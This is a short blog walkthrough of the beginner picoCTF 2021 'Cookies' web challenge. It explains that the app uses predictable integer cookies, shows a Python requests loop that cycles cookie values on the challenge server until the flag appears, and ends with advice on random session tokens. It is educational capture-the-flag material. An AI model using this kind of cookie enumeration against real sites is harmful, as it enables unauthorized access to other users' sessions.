---
title: "picoCTF 2021 — Cookies"
description: "HTTP cookie auditing walkthrough for picoCTF 2021 Cookies: inspecting sequential numeric cookie indices with curl and a short Python requests loop."
pubDate: "2026-11-18"
slug: "picoctf-2021-cookies"
category: "Web"
series: "picoctf"
seriesOrder: 60
difficulty: "Beginner"
tags: ["picoctf", "web", "cookies-sessions", "automation", "csrf"]
officialUrl: "https://play.picoctf.org/"
comments: true
readingTime: 3
---

# picoCTF 2021 — Cookies

Halloo **SuiiKawaii** dessu!! Checking how a web app trusts sequential cookie integers — **picoCTF 2021 — Cookies** is a clean Python `requests` automation warm-up!

![Suisei](/assets/images/formulaone/suipad.gif)

## Task

A cookie-search web app sets a cookie `name=0` (or `1`, `2`...) when you search for `"snickerdoodle"`. Find which cookie ID prints the flag.

---

## A little bit of Theory

- Unsigned, predictable integer cookies (`name=0..25`) can be enumerated cleanly via `curl -b "name=<i>"` or Python `requests`.

---

## Solution

```python
import requests

URL = "http://mercury.picoctf.net:<PORT>/check"
for i in range(30):
    r = requests.get(URL, cookies={"name": str(i)})
    if "picoCTF{" in r.text:
        print(f"[name={i}] Found flag!")
        for line in r.text.splitlines():
            if "picoCTF{" in line:
                print(line.strip())
        break
```

---

## Troubleshooting & Defense

- Real session tokens should be random 128+ bit opaque IDs (or signed/encrypted with `HttpOnly`, `Secure`, `SameSite=Lax`).

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
